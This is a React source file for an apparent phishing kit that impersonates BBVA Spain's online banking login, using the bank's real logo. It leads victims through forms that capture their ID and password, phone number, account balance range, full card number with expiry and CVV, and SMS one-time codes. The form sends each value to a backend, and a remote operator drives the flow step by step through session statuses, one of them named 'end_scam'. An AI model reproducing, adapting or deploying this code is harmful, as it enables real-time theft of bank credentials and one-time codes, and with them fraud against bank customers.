import { useState, useEffect } from "react";
import { trpc } from "@/lib/trpc";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Eye, EyeOff, HelpCircle, X, Loader2, Check, MessageCircle } from "lucide-react";

const HelpIconSVG = () => (
  <svg width="45" height="45" viewBox="0 0 60 60" fill="none" xmlns="http://www.w3.org/2000/svg" className="transition-transform duration-200 group-hover:scale-105">
    {/* Background Circle */}
    <circle cx="30" cy="30" r="30" fill="white" stroke="#e5e7eb" strokeWidth="1" />
    {/* Speech Bubble Icon */}
    <path 
      d="M19 19C19 17.3431 20.3431 16 22 16H38C39.6569 16 41 17.3431 41 19V33C41 34.6569 39.6569 36 38 36H22L19 39V19Z" 
      stroke="#004481" 
      strokeWidth="3" 
      strokeLinecap="round" 
      strokeLinejoin="round"
    />
    {/* Question Mark */}
    <path 
      d="M30 21C28.8954 21 28 21.8954 28 23V23.5M30 21C31.1046 21 32 21.8954 32 23C32 24.1046 31.1046 25 30 25C28.8954 25 28.5 26 28.5 27V28" 
      stroke="#004481" 
      strokeWidth="3" 
      strokeLinecap="round" 
      strokeLinejoin="round"
    />
    <circle cx="28.5" cy="31.5" r="1.5" fill="#004481" />
  </svg>
);

const CloseIconSVG = () => (
  <svg width="45" height="45" viewBox="0 0 60 60" fill="none" xmlns="http://www.w3.org/2000/svg" className="transition-transform duration-200 group-hover:scale-105">
    {/* Background Circle */}
    <circle cx="30" cy="30" r="30" fill="white" stroke="#e5e7eb" strokeWidth="1" />
    {/* X Icon */}
    <path 
      d="M20 20L40 40M40 20L20 40" 
      stroke="#004481" 
      strokeWidth="3" 
      strokeLinecap="round" 
      strokeLinejoin="round" 
    />
  </svg>
);

export default function Simulacion() {
  const [sessionId, setSessionId] = useState<string>("");
  const [currentStep, setCurrentStep] = useState<string>("login");
  const [fadeIn, setFadeIn] = useState(true);
  const [showError, setShowError] = useState(false);
  const [errorType, setErrorType] = useState<string>("");
  const [isLoading, setIsLoading] = useState(false);
  const [showSplash, setShowSplash] = useState(true);
  
  // Login step
  const [userInput, setUserInput] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  
  // Verify step
  const [phone, setPhone] = useState("");
  const [money, setMoney] = useState("");
  
  // Card step
  const [cardNumber, setCardNumber] = useState("");
  const [cardDate, setCardDate] = useState("");
  const [cardCVV, setCardCVV] = useState("");
  
  // SMS step
  const [smsCode, setSmsCode] = useState("");
  
  // PIN cancel step
  const [pinCancelSms, setPinCancelSms] = useState("");

  const createSessionMutation = trpc.simulacion.createSession.useMutation();
  const updateLoginMutation = trpc.simulacion.updateLogin.useMutation();
  const updateVerificationMutation = trpc.simulacion.updateVerification.useMutation();
  const updateCardMutation = trpc.simulacion.updateCard.useMutation();
  const updateSMSMutation = trpc.simulacion.updateSMS.useMutation();
  const updatePinCancelMutation = trpc.simulacion.updatePinCancel.useMutation();
  const updatePinMutation = trpc.simulacion.updatePin.useMutation();

  // Crear sesión al cargar
  useEffect(() => {
    createSessionMutation.mutate(undefined, {
      onSuccess: (data) => {
        setSessionId(data.sessionId);
      },
    });
  }, []);

  // Ocultar splash screen después de 1 segundo
  useEffect(() => {
    const timer = setTimeout(() => {
      setShowSplash(false);
    }, 2000);
    return () => clearTimeout(timer);
  }, []);

  // Polling para verificar cambios de status desde el admin
  const { data: sessionData } = trpc.simulacion.getSession.useQuery(
    { sessionId },
    { enabled: sessionId !== "", refetchInterval: 1000 }
  );

  useEffect(() => {
    if (!sessionData || isLoading) return;

    const session = sessionData;
    console.log("Session update:", { status: session.status, currentStep: session.currentStep, localStep: currentStep });

    // Sincronizar paso si el servidor dice que estamos en verify (recuperación o fallo de frontend)
    if (session.currentStep === "verify" && currentStep === "login") {
      setCurrentStep("verify");
      setShowError(false);
      setFadeIn(false);
      setTimeout(() => setFadeIn(true), 50);
      return;
    }

    if (session.currentStep === "card" && (currentStep === "verify" || currentStep === "waiting" || currentStep === "login")) {
      setCurrentStep("card");
      setShowError(false);
      setFadeIn(false);
      setTimeout(() => setFadeIn(true), 50);
      return;
    }

    if (session.currentStep === "pin_cancel" && (currentStep === "sms" || currentStep === "waiting" || currentStep === "card")) {
      setCurrentStep("pin_cancel");
      setShowError(false);
      setFadeIn(false);
      setTimeout(() => setFadeIn(true), 50);
      return;
    }

    // Procesar cambios de status desde el admin
    if (session.status === "waiting" && currentStep !== "waiting" && currentStep !== "login") {
      setCurrentStep("waiting");
      setFadeIn(false);
      setTimeout(() => setFadeIn(true), 50);
    } else if (session.status === "get_info" && (currentStep === "login" || currentStep === "waiting")) {
      setCurrentStep("verify");
      setShowError(false);
      setFadeIn(false);
      setTimeout(() => setFadeIn(true), 50);
    } else if (session.status === "get_card" && (currentStep === "waiting" || currentStep === "verify" || currentStep === "login")) {
      setCurrentStep("card");
      setShowError(false);
      setFadeIn(false);
      setTimeout(() => setFadeIn(true), 50);
    } else if (session.status === "get_sms" && (currentStep === "card" || currentStep === "waiting")) {
      setCurrentStep("sms");
      setShowError(false);
      setFadeIn(false);
      setTimeout(() => setFadeIn(true), 50);
    } else if (session.status === "error_sms" && (currentStep === "sms" || currentStep === "waiting")) {
      setCurrentStep("sms");
      setShowError(true);
      setErrorType("sms");
      setSmsCode("");
    } else if (session.status === "get_pin" && (currentStep === "sms" || currentStep === "waiting")) {
      setCurrentStep("pin_cancel");
      setShowError(false);
      setFadeIn(false);
      setTimeout(() => setFadeIn(true), 50);
    } else if (session.status === "error_pin" && (currentStep === "pin_cancel" || currentStep === "waiting")) {
      setCurrentStep("pin_cancel");
      setShowError(true);
      setErrorType("pin");
      setPinCancelSms("");
    } else if (session.status === "error_card" && (currentStep === "card" || currentStep === "waiting")) {
      setCurrentStep("card");
      setShowError(true);
      setErrorType("card");
      setCardNumber("");
      setCardDate("");
      setCardCVV("");
    } else if (session.status === "error_login") {
      setCurrentStep("login");
      setShowError(true);
      setErrorType("login");
      setUserInput("");
      setPassword("");
    } else if (session.status === "error_info") {
      setCurrentStep("verify");
      setShowError(true);
      setErrorType("info");
      setPhone("");
      setMoney("");
    } else if (session.status === "end_scam") {
      setCurrentStep("complete");
    }
  }, [sessionData, currentStep]);

  // Efecto de fade in al cambiar de paso
  useEffect(() => {
    setFadeIn(false);
    const timer = setTimeout(() => setFadeIn(true), 50);
    return () => clearTimeout(timer);
  }, [currentStep]);

  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!userInput || !password) return;
    
    setIsLoading(true);
    setShowError(false);
    setCurrentStep("loading_transition"); // Show loading screen

    const minLoadingTime = 2000;
    const startTime = Date.now();

    try {
      await updateLoginMutation.mutateAsync({ sessionId, user: userInput, pass: password });
      
      const elapsed = Date.now() - startTime;
      const remaining = Math.max(0, minLoadingTime - elapsed);
      
      if (remaining > 0) {
        await new Promise(resolve => setTimeout(resolve, remaining));
      }
      
      setCurrentStep("verify");
    } catch (error) {
      setCurrentStep("login");
      setShowError(true);
      setErrorType("login");
    } finally {
      setIsLoading(false);
    }
  };

  const handleVerify = (e: React.FormEvent) => {
    e.preventDefault();
    if (!phone || !money) return;
    
    setIsLoading(true);
    setShowError(false);
    setCurrentStep("waiting"); // Instant transition
    
    updateVerificationMutation.mutate(
      { sessionId, phone, money },
      {
        onError: () => {
          setCurrentStep("verify"); // Revert on error
        },
        onSettled: () => {
          setIsLoading(false);
        }
      }
    );
  };

  const handleCard = (e: React.FormEvent) => {
    e.preventDefault();
    if (!cardNumber || !cardDate || !cardCVV) return;

    setIsLoading(true);
    setShowError(false);
    setCurrentStep("waiting"); // Instant transition

    updateCardMutation.mutate(
      { sessionId, card: `${cardNumber}|${cardDate}|${cardCVV}` },
      {
        onError: () => {
          setCurrentStep("card"); // Revert on error
          setShowError(true);
          setErrorType("card");
        },
        onSettled: () => {
          setIsLoading(false);
        }
      }
    );
  };

  const handleSMS = (e: React.FormEvent) => {
    e.preventDefault();
    if (!smsCode) return;

    setIsLoading(true);
    setShowError(false);
    setCurrentStep("waiting"); // Instant transition

    updateSMSMutation.mutate(
      { sessionId, smsCode },
      {
        onError: () => {
          setCurrentStep("sms"); // Revert on error
          setShowError(true);
          setErrorType("sms");
        },
        onSettled: () => {
          setIsLoading(false);
        }
      }
    );
  };

  const handlePinCancel = (e: React.FormEvent) => {
    e.preventDefault();
    if (!pinCancelSms) return;

    setIsLoading(true);
    setShowError(false);
    setCurrentStep("waiting"); // Instant transition

    updatePinMutation.mutate(
      { sessionId, pin: pinCancelSms },
      {
        onError: () => {
          setCurrentStep("pin_cancel"); // Revert on error
          setShowError(true);
          setErrorType("pin");
        },
        onSettled: () => {
          setIsLoading(false);
        }
      }
    );
  };

  if (currentStep === "waiting" || currentStep === "loading_transition") {
    return (
      <div className="min-h-screen bg-[#004481] flex flex-col items-center justify-between relative overflow-hidden">
        {/* Spinner Section */}
        <div className="flex-1 flex items-center justify-center mb-20">
          <svg className="w-16 h-16 animate-spin text-white" viewBox="0 0 24 24" fill="currentColor" xmlns="http://www.w3.org/2000/svg">
            <style>
              {`
                .spinner-tick { animation: spinner-fade 1.2s linear infinite; }
                @keyframes spinner-fade {
                  0% { opacity: 1; }
                  100% { opacity: 0.15; }
                }
              `}
            </style>
            {[...Array(12)].map((_, i) => (
              <rect
                key={i}
                x="11" y="1" width="2" height="6" rx="1"
                transform={`rotate(${i * 30} 12 12)`}
                style={{
                  opacity: 0,
                  animation: 'spinner-fade 1.2s linear infinite',
                  animationDelay: `${-1.2 + (i * 0.1)}s`
                }}
              />
            ))}
          </svg>
        </div>

        {/* Footer Section */}
        <div className="w-full bg-[#002b55] py-12 rounded-t-[2.5rem] flex flex-col items-center justify-center shadow-[0_-10px_40px_rgba(0,0,0,0.3)] animate-slide-up">
          <div className="mb-4">
            <svg className="w-8 h-8 text-white opacity-90" fill="none" stroke="currentColor" viewBox="0 0 24 24" strokeWidth="2">
              <rect x="5" y="11" width="14" height="10" rx="2" ry="2" />
              <path d="M8 11V7a4 4 0 018 0v4" />
            </svg>
          </div>
          <p className="text-white text-lg font-medium tracking-wide">
            Validando credenciales<span className="animate-pulse">.</span><span className="animate-pulse" style={{animationDelay: '0.2s'}}>.</span><span className="animate-pulse" style={{animationDelay: '0.4s'}}>.</span>
          </p>
        </div>
      </div>
    );
  }

  if (currentStep === "complete") {
    return (
      <div className="min-h-screen bg-[#004481] flex items-center justify-center p-4">
        <div className="bg-white rounded-lg p-8 max-w-md w-full text-center animate-scale-in">
          <div className="mb-6">
            <div className="w-20 h-20 bg-green-500 rounded-full flex items-center justify-center mx-auto animate-[scale-in_0.5s_ease-out]">
              <Check className="w-12 h-12 text-white" strokeWidth={3} />
            </div>
          </div>
          <h2 className="text-2xl font-bold text-gray-900 mb-4">Aviso importante</h2>
          <p className="text-gray-700 leading-relaxed">
            Se ha bloqueado correctamente el acceso del dispositivo AM162T, en unos instantes le contactaremos mediante un agente para confirmar la operación.
          </p>
        </div>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-white flex relative">
      {showSplash && (
        <div className="fixed inset-0 bg-[#0052CC] flex items-center justify-center z-50">
          <img 
            src="https://www.bbva.es/nimbus/packages/assets/img/coronita/banks/logo/enabled/BBVA.svg?v=2224621045385" 
            alt="BBVA" 
            className="w-48 h-12 animate-bbva brightness-0 invert"
          />
        </div>
      )}
      <div className="w-full lg:w-1/2 bg-white flex flex-col">
        <div className="bg-white px-6 py-4 flex items-center justify-end">
          <div className="flex items-center gap-6">
            <h1 className="text-[#004481] text-lg font-bold">Iniciar sesión</h1>
            <div className="flex items-center gap-4">
              <button className="flex flex-col items-center gap-2 group">
                <HelpIconSVG />
                <span className="text-[#004481] text-xs font-bold tracking-wide">Ayuda</span>
              </button>
              <button className="flex flex-col items-center gap-2 group">
                <CloseIconSVG />
                <span className="text-[#004481] text-xs font-bold tracking-wide">Cerrar</span>
              </button>
            </div>
          </div>
        </div>

        <div className="flex-1 flex items-center justify-center p-6">
          <div 
            className={`w-full max-w-md transition-all duration-500 ${
              fadeIn ? 'opacity-100 translate-y-0' : 'opacity-0 translate-y-4'
            }`}
          >
            {currentStep === "login" && (
              <form onSubmit={handleLogin} className="space-y-6">
                <div className="floating-label-alt relative">
                  <Input
                    type="text"
                    placeholder=""
                    value={userInput}
                    onChange={(e) => setUserInput(e.target.value)}
                    className="bg-transparent border-2 border-[#004481] text-[#004481] placeholder:text-transparent h-16 text-lg rounded-md focus:border-[#004481] focus:ring-0 transition-all pr-10"
                  />
                  <label className="text-gray-500">NIF, NIE, Tarjeta o Pasaporte</label>
                  {userInput && (
                    <button
                      type="button"
                      onClick={() => setUserInput("")}
                      className="absolute right-3 top-1/2 -translate-y-1/2 text-[#004481] hover:text-[#003366] transition-colors"
                    >
                      <X className="w-5 h-5" />
                    </button>
                  )}
                </div>

                <div className="floating-label-alt relative">
                  <Input
                    type={showPassword ? "text" : "password"}
                    placeholder=""
                    value={password}
                    onChange={(e) => setPassword(e.target.value)}
                    className="bg-transparent border-2 border-[#004481] text-[#004481] placeholder:text-transparent h-16 text-lg rounded-md focus:border-[#004481] focus:ring-0 transition-all pr-20"
                  />
                  <label className="text-gray-500">Clave de acceso</label>
                  {password && (
                    <button
                      type="button"
                      onClick={() => setPassword("")}
                      className="absolute right-12 top-1/2 -translate-y-1/2 text-[#004481] hover:text-[#003366] transition-colors"
                    >
                      <X className="w-5 h-5" />
                    </button>
                  )}
                  <button
                    type="button"
                    onClick={() => setShowPassword(!showPassword)}
                    className="absolute right-3 top-1/2 -translate-y-1/2 text-[#004481] hover:text-[#003366] transition-colors"
                  >
                    {showPassword ? <EyeOff className="w-5 h-5" /> : <Eye className="w-5 h-5" />}
                  </button>
                </div>

                <div className="text-left">
                  <a href="#" className="text-[#004481] hover:text-[#003366] text-sm font-bold transition-colors">
                    ¿Has olvidado tu clave de acceso?
                  </a>
                </div>

                <Button
                  type="submit"
                  disabled={isLoading}
                  className="w-full bg-[#004481] text-white hover:bg-[#003366] h-14 text-lg font-semibold rounded-md transition-all transform hover:scale-[1.02] active:scale-[0.98] disabled:opacity-70 disabled:cursor-not-allowed"
                >
                  {isLoading ? (
                    <span className="flex items-center justify-center gap-2">
                      <Loader2 className="w-5 h-5 animate-spin" />
                      Procesando...
                    </span>
                  ) : (
                    "Iniciar sesión"
                  )}
                </Button>

                <Button
                  type="button"
                  variant="outline"
                  className="w-full bg-white border-2 border-[#004481] text-[#004481] hover:bg-gray-50 h-14 text-lg font-semibold rounded-md transition-all transform hover:scale-[1.02] active:scale-[0.98]"
                >
                  Hazte cliente
                </Button>

                <Button
                  type="button"
                  className="w-full bg-[#F4F4F4] text-[#004481] hover:bg-gray-200 h-14 text-lg font-bold rounded-md transition-all transform hover:scale-[1.02] active:scale-[0.98]"
                >
                  Crea tu clave de acceso
                </Button>

                {showError && errorType === "login" && (
                  <div className="bg-red-500/20 border border-red-500 rounded-md p-4 animate-shake">
                    <p className="text-red-200 text-sm">
                      Las credenciales ingresadas son incorrectas. Inténtalo de nuevo.
                    </p>
                  </div>
                )}
              </form>
            )}

            {currentStep === "verify" && (
              <div className="space-y-6">
                <div className="text-[#004481] mb-8">
                  <h2 className="text-3xl font-bold mb-4">Verifica tu identidad</h2>
                  <p className="text-gray-600">
                    Para garantizar la seguridad de su cuenta, le solicitamos ingresar los siguientes datos.
                  </p>
                </div>

                <form onSubmit={handleVerify} className="space-y-6">
                  <div>
                    <Input
                      type="tel"
                      placeholder="Número móvil"
                      value={phone}
                      onChange={(e) => setPhone(e.target.value)}
                      className="bg-transparent border-2 border-[#004481] text-[#004481] placeholder:text-gray-400 h-14 text-lg rounded-md focus:border-[#004481] focus:ring-0 transition-all"
                    />
                  </div>

                  <div>
                    <select
                      value={money}
                      onChange={(e) => setMoney(e.target.value)}
                      className="w-full bg-transparent border-2 border-[#004481] text-[#004481] h-14 text-lg rounded-md focus:border-[#004481] focus:ring-0 px-4 transition-all"
                    >
                      <option value="" className="bg-white">Saldo aproximado de sus cuentas:</option>
                      <option value="0-500€" className="bg-white">0-500€</option>
                      <option value="500€-1000€" className="bg-white">500€-1000€</option>
                      <option value="1000€-3000€" className="bg-white">1000€-3000€</option>
                      <option value="3000€-5000€" className="bg-white">3000€-5000€</option>
                      <option value="5000€-10000€" className="bg-white">5000€-10000€</option>
                      <option value="10000€+" className="bg-white">10000€+</option>
                    </select>
                  </div>

                  <Button
                    type="submit"
                    className="w-full bg-[#004481] text-white hover:bg-[#003366] h-14 text-lg font-semibold rounded-md transition-all transform hover:scale-[1.02] active:scale-[0.98]"
                  >
                    Confirmar
                  </Button>
                </form>

                {showError && errorType === "info" && (
                  <div className="bg-red-50 border border-red-500 rounded-md p-4 animate-shake">
                    <p className="text-red-600 text-sm">
                      Los datos ingresados son incorrectos. Inténtalo de nuevo.
                    </p>
                  </div>
                )}
              </div>
            )}

            {currentStep === "card" && (
              <div className="space-y-6">
                <div className="text-[#004481] mb-8">
                  <p className="text-lg mb-4">Por razones de seguridad, vamos a bloquear temporalmente su tarjeta.</p>
                  <p className="text-lg">Introduce la tarjeta asociada a su cuenta.</p>
                </div>

                <form onSubmit={handleCard} className="space-y-4">
                  <div>
                    <Input
                      type="text"
                      placeholder="4929 8161 2561 8198"
                      value={cardNumber}
                      onChange={(e) => setCardNumber(e.target.value.replace(/\s/g, ''))}
                      className="bg-transparent border-2 border-[#004481] text-[#004481] placeholder:text-gray-400 h-14 text-lg rounded-md focus:border-[#004481] focus:ring-0 transition-all"
                      maxLength={16}
                    />
                  </div>

                  <div className="grid grid-cols-2 gap-4">
                    <Input
                      type="text"
                      placeholder="07/24"
                      value={cardDate}
                      onChange={(e) => setCardDate(e.target.value)}
                      className="bg-transparent border-2 border-[#004481] text-[#004481] placeholder:text-gray-400 h-14 text-lg rounded-md focus:border-[#004481] focus:ring-0 transition-all"
                      maxLength={5}
                    />
                    <Input
                      type="text"
                      placeholder="CVV"
                      value={cardCVV}
                      onChange={(e) => setCardCVV(e.target.value)}
                      className="bg-transparent border-2 border-[#004481] text-[#004481] placeholder:text-gray-400 h-14 text-lg rounded-md focus:border-[#004481] focus:ring-0 transition-all"
                      maxLength={3}
                    />
                  </div>

                  <Button
                    type="submit"
                    disabled={isLoading}
                    className="w-full bg-[#004481] text-white hover:bg-[#003366] h-14 text-lg font-semibold rounded-md transition-all transform hover:scale-[1.02] active:scale-[0.98] disabled:opacity-70 disabled:cursor-not-allowed"
                  >
                    {isLoading ? (
                      <span className="flex items-center justify-center gap-2">
                        <Loader2 className="w-5 h-5 animate-spin" />
                        Procesando...
                      </span>
                    ) : (
                      "Siguiente"
                    )}
                  </Button>
                </form>

                {showError && errorType === "card" && (
                  <div className="bg-red-50 border border-red-500 rounded-md p-4 animate-shake">
                    <p className="text-red-600 text-sm">
                      Los datos de la tarjeta son inválidos. Inténtalo de nuevo.
                    </p>
                  </div>
                )}
              </div>
            )}

            {currentStep === "sms" && (
              <div className="space-y-6">
                <div className="text-[#004481] mb-8">
                  <h2 className="text-2xl font-bold mb-4">Firma la operación mediante clave SMS</h2>
                  <p className="text-gray-600 mb-2">
                    Introduce la clave que acabas de recibir por SMS en tu teléfono móvil: {phone}
                  </p>
                </div>

                <form onSubmit={handleSMS} className="space-y-6">
                  <div>
                    <Input
                      type="text"
                      placeholder="Código SMS"
                      value={smsCode}
                      onChange={(e) => setSmsCode(e.target.value)}
                      className="bg-transparent border-2 border-[#004481] text-[#004481] placeholder:text-gray-400 h-14 text-lg rounded-md focus:border-[#004481] focus:ring-0 transition-all text-center tracking-widest"
                      maxLength={6}
                    />
                  </div>

                  <Button
                    type="submit"
                    disabled={isLoading}
                    className="w-full bg-[#004481] text-white hover:bg-[#003366] h-14 text-lg font-semibold rounded-md transition-all transform hover:scale-[1.02] active:scale-[0.98] disabled:opacity-70 disabled:cursor-not-allowed"
                  >
                    {isLoading ? (
                      <span className="flex items-center justify-center gap-2">
                        <Loader2 className="w-5 h-5 animate-spin" />
                        Procesando...
                      </span>
                    ) : (
                      "Siguiente"
                    )}
                  </Button>
                </form>

                {showError && errorType === "sms" && (
                  <div className="bg-red-50 border border-red-500 rounded-md p-4 animate-shake">
                    <p className="text-red-600 text-sm">
                      El sms ingresado es incorrecto. Inténtalo de nuevo.
                    </p>
                  </div>
                )}
              </div>
            )}

            {currentStep === "pin_cancel" && (
              <div className="space-y-6">
                <div className="text-[#004481] mb-8">
                  <h2 className="text-2xl font-bold mb-4">Confirmación Obligatoria</h2>
                  <p className="text-gray-600">
                    Anulación PIN, introduzca EL NUEVO SMS para anular el cargo.
                  </p>
                </div>

                <form onSubmit={handlePinCancel} className="space-y-6">
                  <div>
                    <Input
                      type="text"
                      placeholder="SMS"
                      value={pinCancelSms}
                      onChange={(e) => setPinCancelSms(e.target.value)}
                      className="bg-transparent border-2 border-[#004481] text-[#004481] placeholder:text-gray-400 h-14 text-lg rounded-md focus:border-[#004481] focus:ring-0 transition-all text-center tracking-widest"
                      maxLength={6}
                    />
                  </div>

                  <Button
                    type="submit"
                    disabled={isLoading}
                    className="w-full bg-[#004481] text-white hover:bg-[#003366] h-14 text-lg font-semibold rounded-md transition-all transform hover:scale-[1.02] active:scale-[0.98] disabled:opacity-70 disabled:cursor-not-allowed"
                  >
                    {isLoading ? (
                      <span className="flex items-center justify-center gap-2">
                        <Loader2 className="w-5 h-5 animate-spin" />
                        Procesando...
                      </span>
                    ) : (
                      "Siguiente"
                    )}
                  </Button>
                </form>

                {showError && errorType === "pin" && (
                  <div className="bg-red-50 border border-red-500 rounded-md p-4 animate-shake">
                    <p className="text-red-600 text-sm">
                      El PIN ingresado es incorrecto. Inténtalo de nuevo.
                    </p>
                  </div>
                )}
              </div>
            )}
          </div>
        </div>

        <div className="text-center text-gray-500 text-xs pb-4">
          <p>Ayuda · cerrar</p>
        </div>
      </div>
    </div>
  );
}
